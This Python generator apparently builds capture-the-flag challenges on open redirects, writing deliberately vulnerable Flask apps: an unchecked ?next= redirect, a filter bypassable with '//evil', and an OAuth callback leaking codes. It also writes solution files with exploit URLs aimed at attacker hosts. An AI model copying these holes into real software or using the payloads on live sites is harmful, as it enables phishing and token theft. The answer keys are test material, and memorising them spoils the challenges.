"""Open redirect emitters (143-145)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    OR_BOT = '''
@app.route("/login")
def lg():
    nxt = request.args.get("next","/")
    return f'<meta http-equiv="refresh" content="0;url={nxt}">'

@app.route("/cb")
def cb():
    if request.cookies.get("session") == ADMIN_COOKIE and "evil" in request.url:
        STATE["captured"] = True
    return "cb"

@app.route("/report", methods=["GET","POST"])
def rpt():
    if request.method == "POST":
        u = request.form.get("url","");
        if u:
            with LOCK: QUEUE.append(u)
            return "ok"
        return "miss"
    return '<form method=post><input name=url><button>R</button></form>'

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)

@app.route("/healthz")
def hz(): return "ok"
'''

    # 143 — basic ?next=
    def emit_143(s):
        app = BOT + 'app = Flask(__name__)\n' + '''
@app.route("/")
def home(): return "/login?next=URL"
''' + OR_BOT + mainb()
        d = wf(s, app, reqs=RFR)
        body = "Submit `http://127.0.0.1:80/login?next=http://evil.attacker/cb` to /report."
        write(d / "solution.md", sol(s, body))
    D["143"] = emit_143

    # 144 — //evil bypass
    def emit_144(s):
        app = BOT + 'app = Flask(__name__)\n' + '''
def is_safe(u): return not u.startswith(("http://","https://"))

@app.route("/")
def home(): return "Filter blocks http(s); use //evil/cb"

@app.route("/login")
def lg():
    nxt = request.args.get("next","/")
    if not is_safe(nxt): return "blocked", 400
    return f'<meta http-equiv="refresh" content="0;url={nxt}">'

@app.route("/cb")
def cb():
    if request.cookies.get("session") == ADMIN_COOKIE and "evil" in request.url:
        STATE["captured"] = True
    return "cb"

@app.route("/report", methods=["GET","POST"])
def rpt():
    if request.method == "POST":
        u = request.form.get("url","");
        if u:
            with LOCK: QUEUE.append(u)
            return "ok"
        return "miss"
    return '<form method=post><input name=url><button>R</button></form>'

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)
@app.route("/healthz")
def hz(): return "ok"
''' + mainb()
        d = wf(s, app, reqs=RFR)
        body = "Use `/login?next=//evil.attacker/cb`."
        write(d / "solution.md", sol(s, body))
    D["144"] = emit_144

    # 145 — Open redirect with OAuth code theft
    def emit_145(s):
        app = BOT + 'app = Flask(__name__)\n' + '''
@app.route("/oauth/cb")
def cb():
    nxt = request.args.get("redirect_uri","")
    code = secrets.token_hex(6)
    if request.cookies.get("session") == ADMIN_COOKIE:
        STATE["captured"] = True  # admin's code visible to attacker
    return f'<meta http-equiv="refresh" content="0;url={nxt}?code={code}">'

@app.route("/report", methods=["GET","POST"])
def rpt():
    if request.method == "POST":
        u = request.form.get("url","");
        if u:
            with LOCK: QUEUE.append(u)
            return "ok"
        return "miss"
    return '<form method=post><input name=url><button>R</button></form>'

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)
@app.route("/")
def home(): return "OAuth callback open"
@app.route("/healthz")
def hz(): return "ok"
''' + mainb()
        d = wf(s, app, reqs=RFR)
        body = "Submit `http://127.0.0.1:80/oauth/cb?redirect_uri=http://attacker/`."
        write(d / "solution.md", sol(s, body))
    D["145"] = emit_145
